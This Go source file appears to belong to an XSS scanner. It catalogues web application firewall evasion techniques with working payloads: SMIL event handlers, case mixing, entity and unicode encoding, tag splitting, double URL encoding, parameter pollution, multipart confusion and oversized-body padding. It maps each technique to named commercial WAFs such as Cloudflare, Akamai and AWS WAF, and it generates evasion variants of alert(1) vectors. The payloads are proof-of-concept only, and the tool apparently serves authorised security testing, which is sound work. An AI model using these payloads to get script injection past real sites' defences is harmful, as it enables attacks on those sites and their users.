package detection

import (
	"fmt"
	"sort"
	"strings"
)

// BypassTechnique is one documented WAF evasion technique.
type BypassTechnique struct {
	Key         string
	Name        string
	Description string
	Payloads    []string
}

// bypassPool is the shared set of documented evasion techniques.
var bypassPool = map[string]BypassTechnique{
	"smil_animate": {
		Key:         "smil_animate",
		Name:        "SMIL animate onbegin",
		Description: "SVG SMIL timing events (animate/discard/set) trigger JavaScript without onerror/onload keywords, evading rules that only inspect classic event handler attributes.",
		Payloads: []string{
			`<svg><animate onbegin=alert(1) attributeName=x dur=1s>`,
			`<svg><discard onbegin=alert(1)></svg>`,
			`<svg><set onbegin=alert(1) attributeName=x></svg>`,
		},
	},
	"smil_href_click": {
		Key:         "smil_href_click",
		Name:        "SMIL href animate (requires user click)",
		Description: "SMIL animate rewrites an anchor href to javascript: at runtime; the click happens after the attribute rewrite, so request-time inspection sees only an innocent SVG/rect.",
		Payloads: []string{
			`<svg><animate xlink:href=#x attributeName=href values=javascript:alert(1) /><a id=x><rect width=100 height=100 /></a>`,
		},
	},
	"case_mix": {
		Key:         "case_mix",
		Name:        "Tag/attribute case mixing",
		Description: "HTML is case-insensitive while many regex rules are not. Mixed-case and slash-separated tags evade case-sensitive signatures.",
		Payloads: []string{
			`<sVg/oNloAd=alert(1)>`,
			`<iMg SrC=x oNeRrOr=alert(1)>`,
			`<ScRiPt>alert(1)</sCRipt>`,
		},
	},
	"junk_whitespace": {
		Key:         "junk_whitespace",
		Name:        "Junk whitespace inside tags",
		Description: "Browsers accept tabs/newlines/CR inside tags between the tag name and attributes, while many regexes expect `<tag onload` contiguously.",
		Payloads: []string{
			"<svg\tonload=alert(1)>",
			"<svg\nonload=alert(1)>",
			"<img\tsrc=x\tonerror=alert(1)>",
		},
	},
	"comment_js": {
		Key:         "comment_js",
		Name:        "JS comment injection",
		Description: "JavaScript comments can be placed inside code and between tag/attribute tokens without changing execution.",
		Payloads: []string{
			`<svg/**/onload=alert(1)>`,
			`<script>alert/**/(1)</script>`,
		},
	},
	"entity_parens": {
		Key:         "entity_parens",
		Name:        "HTML entity encoded parentheses",
		Description: "Event handler contents are HTML-decoded before JS parsing, so named/numeric entities for ( and ) bypass signature checks on the literal call.",
		Payloads: []string{
			`<img src=x onerror=alert&#40;1&#41;>`,
			`<img src=x onerror=alert&#x28;&#x31;&#x29;>`,
		},
	},
	"unicode_js": {
		Key:         "unicode_js",
		Name:        "Unicode-escaped identifiers",
		Description: "JavaScript identifiers can contain unicode escapes, so `alert` can be written as \\u0061lert while remaining valid JS.",
		Payloads: []string{
			`<script>\u0061lert(1)</script>`,
			`<img src=x onerror="\u0061lert(1)">`,
		},
	},
	"tag_split": {
		Key:         "tag_split",
		Name:        "Nested tag splitting",
		Description: "Splitting a blocked tag name with another tag breaks naive signatures while the browser still reconstructs the intended script element.",
		Payloads: []string{
			`<<script>alert(1)//<</script>`,
			`<scr<script>ipt>alert(1)</scr</script>ipt>`,
		},
	},
	"slash_href": {
		Key:         "slash_href",
		Name:        "Slash-separated href + case-mixed scheme",
		Description: "Unquoted href with slashes and mixed-case scheme evades anchors-on-javascript signatures (documented Akamai bypass style).",
		Payloads: []string{
			`<a/href="jAvAsCrIpT:alert(1)">x</a>`,
			`<a href="jAvascript&#58;alert(1)">x</a>`,
		},
	},
	"double_encode": {
		Key:         "double_encode",
		Name:        "Double URL-encoding",
		Description: "Payloads encoded twice are decoded once by the front layer; if the application decodes again, the WAF never sees the decoded form.",
		Payloads: []string{
			`%253Csvg%2520onload%253Dalert%25281%2529%253E`,
			`%253Cscript%253Ealert%25281%2529%253C%252Fscript%253E`,
		},
	},
	"hpp": {
		Key:         "hpp",
		Name:        "HTTP Parameter Pollution",
		Description: "Repeating the parameter can make a WAF inspect one occurrence while the application consumes another, splitting the payload across both.",
		Payloads: []string{
			`<svg/onload=alert(1)&q=<img src=x onerror=alert(1)>`,
		},
	},
	"oversized_body": {
		Key:         "oversized_body",
		Name:        "Oversized body inspection bypass",
		Description: "Several WAFs stop inspecting request bodies beyond a size limit (e.g. AWS WAF default 8KB). Padding a POST body pushes the payload beyond the inspection window.",
		Payloads: []string{
			`<script>alert(1)</script><!-- repeat padding until the body exceeds the WAF inspection limit -->`,
		},
	},
	"multipart_boundary": {
		Key:         "multipart_boundary",
		Name:        "Multipart boundary confusion",
		Description: "Parser differentials on multipart boundaries (quoting, CRLF handling, boundary length) can hide parts from the WAF while the application still parses them.",
		Payloads: []string{
			`--XSSBOUNDARY
Content-Disposition: form-data; name="q"

<svg onload=alert(1)>
--XSSBOUNDARY--`,
		},
	},
	"polyglot_brutelogic": {
		Key:         "polyglot_brutelogic",
		Name:        "Brutelogic universal polyglot (reflection)",
		Description: "Multi-context polyglot that breaks out of title/style/textarea/script/xmp contexts simultaneously; useful as a reflection canary against WAFs.",
		Payloads: []string{
			`javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/"/-/+/onmouseover=1/+/[*/[]/+alert(1)//'>`,
		},
	},
	"angular_dom": {
		Key:         "angular_dom",
		Name:        "AngularJS template gadget",
		Description: "When the application already uses AngularJS, injected ng-app templates execute through Angular's parser without inline scripts or eval.",
		Payloads: []string{
			`<div ng-app ng-csp>{{constructor.constructor('alert(1)')()}}</div>`,
			`<div ng-app ng-init="constructor.constructor('alert(1)')()"></div>`,
		},
	},
	"lifecycle_events": {
		Key:         "lifecycle_events",
		Name:        "Element lifecycle events",
		Description: "details ontoggle, marquee onstart, input autofocus/onfocus and video/audio error events execute without classic onerror/onload attributes.",
		Payloads: []string{
			`<details open ontoggle=alert(1)>`,
			`<marquee onstart=alert(1)>`,
			`<input autofocus onfocus=alert(1)>`,
			`<video><source onerror=alert(1)>`,
		},
	},
	"bot_mitigation_real_browser": {
		Key:         "bot_mitigation_real_browser",
		Name:        "Bot-mitigation passes with a real browser",
		Description: "DataDome/Kasada/PerimeterX-style solutions are JS-challenge based bot mitigation rather than payload filters. Running the scanner in a real Chrome passes the challenge; payloads are then judged by the underlying rules only.",
		Payloads: []string{
			`<svg onload=alert(1)>`,
		},
	},
}

var wafBypassOrder = []string{
	"smil_animate",
	"smil_href_click",
	"case_mix",
	"junk_whitespace",
	"comment_js",
	"entity_parens",
	"unicode_js",
	"tag_split",
	"slash_href",
	"double_encode",
	"hpp",
	"oversized_body",
	"multipart_boundary",
	"polyglot_brutelogic",
	"angular_dom",
	"lifecycle_events",
	"bot_mitigation_real_browser",
}

// WAFBypassTechniqueSets maps each detected WAF to documented evasion techniques.
var WAFBypassTechniqueSets = map[string][]string{
	"Cloudflare":             {"smil_animate", "smil_href_click", "case_mix", "junk_whitespace", "entity_parens", "polyglot_brutelogic", "angular_dom"},
	"AWS WAF / CloudFront":   {"oversized_body", "case_mix", "double_encode", "junk_whitespace", "unicode_js"},
	"Akamai":                 {"slash_href", "case_mix", "junk_whitespace", "double_encode", "smil_href_click"},
	"Imperva / Incapsula":    {"smil_animate", "case_mix", "junk_whitespace", "polyglot_brutelogic", "double_encode"},
	"ModSecurity":            {"tag_split", "multipart_boundary", "comment_js", "case_mix", "junk_whitespace"},
	"Wordfence":              {"case_mix", "tag_split", "junk_whitespace"},
	"Sucuri":                 {"case_mix", "junk_whitespace", "double_encode"},
	"F5 BIG-IP":              {"case_mix", "junk_whitespace", "double_encode"},
	"Azure WAF / Front Door": {"case_mix", "junk_whitespace", "double_encode", "oversized_body"},
	"Google Cloud Armor":     {"case_mix", "junk_whitespace", "hpp"},
	"DataDome":               {"bot_mitigation_real_browser", "case_mix"},
	"Kasada":                 {"bot_mitigation_real_browser", "case_mix"},
	"HUMAN (PerimeterX)":     {"bot_mitigation_real_browser", "case_mix"},
	"Fastly (SigSci)":        {"case_mix", "junk_whitespace"},
	"Barracuda":              {"case_mix", "junk_whitespace", "double_encode"},
	"Citrix NetScaler":       {"case_mix", "junk_whitespace", "double_encode"},
	"Radware AppWall":        {"case_mix", "junk_whitespace", "double_encode"},
	"FortiWeb":               {"case_mix", "junk_whitespace", "double_encode"},
	"Cloudbric":              {"case_mix", "junk_whitespace"},
	"Generic WAF":            {"case_mix", "junk_whitespace", "double_encode", "tag_split"},
	"Rate-Limiter":           {"case_mix", "junk_whitespace", "double_encode", "tag_split"},
}

// genericKeys are used when no vendor-specific set exists.
var genericBypassKeys = []string{
	"case_mix", "junk_whitespace", "entity_parens", "unicode_js", "comment_js",
	"tag_split", "double_encode", "hpp", "polyglot_brutelogic", "angular_dom",
}

// WAFBypassNames returns every WAF with a bypass technique set (sorted).
func WAFBypassNames() []string {
	var names []string
	for name := range WAFBypassTechniqueSets {
		names = append(names, name)
	}
	sort.Strings(names)
	return names
}

// GenericBypassTechniques returns the generic evasion technique set.
func GenericBypassTechniques() []BypassTechnique {
	return techniquesByKeys(genericBypassKeys)
}

// WAFBypassTechniques returns documented techniques for a detected WAF.
// Unknown WAFs receive the generic evasion set.
func WAFBypassTechniques(wafName string) []BypassTechnique {
	if keys, ok := WAFBypassTechniqueSets[wafName]; ok {
		return techniquesByKeys(keys)
	}
	return GenericBypassTechniques()
}

func techniquesByKeys(keys []string) []BypassTechnique {
	var out []BypassTechnique
	for _, key := range keys {
		if technique, ok := bypassPool[key]; ok {
			out = append(out, technique)
		}
	}
	return out
}

var baseVectors = []string{
	`<svg onload=alert(1)>`,
	`<img src=x onerror=alert(1)>`,
	`<script>alert(1)</script>`,
	`<details open ontoggle=alert(1)>`,
}

func mixCase(s string) string {
	b := []byte(s)
	up := true
	for i := range b {
		if b[i] >= 'a' && b[i] <= 'z' {
			if up {
				b[i] -= 32
			}
			up = !up
		}
	}
	return string(b)
}

// EvasionVariants generates deterministic evasion variants of the base
// alert(1) vectors (case mixing, whitespace junk, comment injection,
// entity encoding, unicode escapes, tag splitting, double encoding).
func EvasionVariants() []string {
	variants := []string{}
	seen := map[string]bool{}

	add := func(v string) {
		if v == "" || seen[v] {
			return
		}
		seen[v] = true
		variants = append(variants, v)
	}

	for _, base := range baseVectors {
		add(base)
		add(mixCase(base))

		// whitespace junk after the tag name
		if strings.HasPrefix(base, "<") {
			name := base[1:]
			add("<\t" + name)
			add("<\n" + name)
		}

		// JS comment inside code
		add(strings.Replace(base, "alert(1)", "alert/**/(1)", 1))
		add(strings.Replace(base, " onload", "/**/onload", 1))
		add(strings.Replace(base, " onerror", "/**/onerror", 1))

		// entity-encoded parens for handler payloads
		if strings.Contains(base, "alert(1)") {
			add(strings.Replace(base, "alert(1)", "alert&#40;1&#41;", 1))
		}

		// unicode escape
		if strings.Contains(base, "alert(1)") {
			add(strings.Replace(base, "alert(1)", `\u0061lert(1)`, 1))
		}

		// tag splitting for script payloads
		if strings.Contains(base, "<script>") {
			add(strings.Replace(base, "<script>", "<<script>alert(1)//<</script>", 1))
		}
	}

	// double URL-encoded svg vector
	add(`%253Csvg%2520onload%253Dalert%25281%2529%253E`)

	// slash-href gadget
	add(`<a/href="jAvAsCrIpT:alert(1)">x</a>`)

	return variants
}

// DescribeVariants renders variants for console output.
func DescribeVariants(variants []string) string {
	if len(variants) == 0 {
		return ""
	}
	return fmt.Sprintf("%d evasion variant(s)", len(variants))
}
